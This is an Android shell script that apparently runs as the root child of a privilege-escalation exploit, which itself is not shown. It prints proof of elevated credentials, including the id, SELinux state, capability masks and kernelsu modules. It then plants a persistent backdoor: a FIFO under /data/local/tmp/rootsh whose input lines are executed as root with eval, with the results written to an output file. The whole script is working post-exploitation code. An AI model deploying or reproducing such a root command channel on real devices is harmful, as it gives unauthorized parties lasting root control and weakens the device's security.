#!/system/bin/sh
# Runs as the (now root) child of the exploit.  Prints the proof that the
# credentials really changed and leaves a small command channel behind.

echo "=== ROOT PROOF ==="
echo "id      : $(id 2>/dev/null)"
echo "context : $(id -Z 2>/dev/null)"
echo "selinux : $(getenforce 2>/dev/null)"
grep -E "^(Uid|Gid|Groups|CapInh|CapPrm|CapEff|CapBnd|CapAmb|Seccomp|NoNewPrivs)" /proc/self/status
echo "modules : $(grep -c "^kernelsu " /proc/modules 2>/dev/null) kernelsu"
echo "=== END ROOT PROOF ==="

# Persistent root channel: send commands into the fifo, read the answers
# back from the out file.  The sleeper keeps the write end open so the
# reader does not see EOF between commands.
D=/data/local/tmp/rootsh
mkdir -p "$D" 2>/dev/null
rm -f "$D/in" "$D/out" 2>/dev/null
if mkfifo "$D/in" 2>/dev/null; then
    ( sleep 86400 > "$D/in" ) &
    (
        while IFS= read -r line; do
            echo "--- $line" >> "$D/out"
            eval "$line" >> "$D/out" 2>&1
            echo "--- rc=$? ---" >> "$D/out"
        done < "$D/in"
    ) &
    echo "root channel ready: $D/in -> $D/out"
fi

echo "[probe] done"
